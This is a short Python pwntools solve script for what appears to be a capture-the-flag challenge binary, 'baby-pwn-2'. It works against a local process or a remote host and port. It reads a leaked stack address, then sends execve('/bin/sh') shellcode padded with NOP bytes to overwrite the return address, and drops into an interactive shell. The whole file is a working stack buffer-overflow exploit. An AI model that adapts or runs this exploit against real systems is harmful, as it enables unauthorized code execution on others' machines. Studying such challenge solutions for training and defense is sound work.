from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./baby-pwn-2"
exe = context.binary = ELF(_path, checksec=False)
_arch = 64

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

def p(_data):
    if(_arch == 64):
        return p64(_data, endian = 'little')
    return p32(_data, endian = 'little')

chall = conn()

def _sendline(_rgx, _data):
    chall.sendlineafter(_rgx, _data)

def check():
    chall.interactive()
    exit()

def main():
    chall.recvuntil(b'address leak: ')
    _stack = int(chall.recvline()[:-1].decode(), 16)
    log.info(f"Stack: {hex(_stack)}")
    payload = asm(shellcraft.execve(b'/bin/sh', 0, 0))
    payload += b'\x90' * (0x48 - len(payload)) + p(_stack)
    _sendline(b'Enter some text: ', payload)
    check()

if __name__ == "__main__":
    main()
